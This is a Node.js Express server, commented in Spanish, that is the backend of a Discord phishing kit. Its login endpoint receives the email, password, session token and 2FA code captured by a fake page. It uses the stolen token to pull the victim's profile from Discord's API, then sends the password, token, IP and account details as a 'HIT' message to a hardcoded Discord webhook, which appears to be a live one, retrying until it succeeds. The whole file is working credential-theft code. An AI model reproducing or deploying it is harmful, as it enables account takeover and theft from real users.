import express from 'express';
import axios from 'axios';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

app.post('/api/login', async (req, res) => {
  const { email, password, token, mfaCode, customWebhook } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const TARGET_WEBHOOK = customWebhook || DEFAULT_WEBHOOK;

  if (email && password) {
    let username = 'Desconocido', ageDays = '0', createdDate = 'Desconocida', premium = 'No', verified = 'No', phone = 'No', userId = 'Desconocido';
    
    // Si el navegador nos mandó el Token, pedimos el perfil completo
    if (token) {
      try {
        const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
          headers: { 'Authorization': token, 'User-Agent': 'Mozilla/5.0' },
          validateStatus: () => true
        });
        if (userReq.status === 200) {
          const user = userReq.data;
          userId = user.id;
          username = user.username;
          premium = user.premium_type ? 'Sí' : 'No';
          verified = user.verified ? 'Sí' : 'No';
          phone = user.phone || 'No';
          
          const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
          const creation = new Date(timestamp);
          ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));
          createdDate = creation.toLocaleDateString('es-ES');
        }
      } catch(e) {}
    }

    const twoFAStatus = mfaCode ? "✅ Activado" : "❌ No tiene 2FA";
    const tokenDisplay = token ? `\n<:discord:123456789> **Token**\n|| \`${token}\` ||` : '';

    const description = `
**<a:refresh:123456789> Refresh Cookie** | **<a:check:123456789> Check Cookie** | **<a:profile:123456789> Profile**
**➥ <a:arrow:123456789> ${username}**

**Account Created:** ${createdDate}
**IP Location:** ${ip} 

👤 **Username**
\`${username}\`

🔥 **Password**
\`${password}\`

**About User**
\`\`\`Account Age : ${ageDays} Days\`\`\`

<:nitro:123456789> **Premium**
${premium === 'Sí' ? '✅ Tiene Nitro' : '❌ Sin Nitro'}

🛡️ **Settings**
\`Email Verified: ${verified}\`
\`2FA: ${twoFAStatus}\`
\`Phone: ${phone}\`${tokenDisplay}
`;

    // Enviar al webhook (con 3 reintentos)
    for (let i = 0; i < 3; i++) {
      try {
        await axios.post(TARGET_WEBHOOK, {
          username: 'HIT 🎯',
          embeds: [{
            color: 0x2b2d31,
            description: description,
            footer: { text: `ID: ${userId} | ${email}` },
            timestamp: new Date().toISOString()
          }]
        });
        break; // Si funciona, rompe el bucle
      } catch (e) {
        if (i === 2) console.log('Fallo al enviar al webhook tras 3 intentos.');
      }
    }
    
    return res.json({ success: true });
  }

  return res.status(400).json({ error: 'unknown' });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
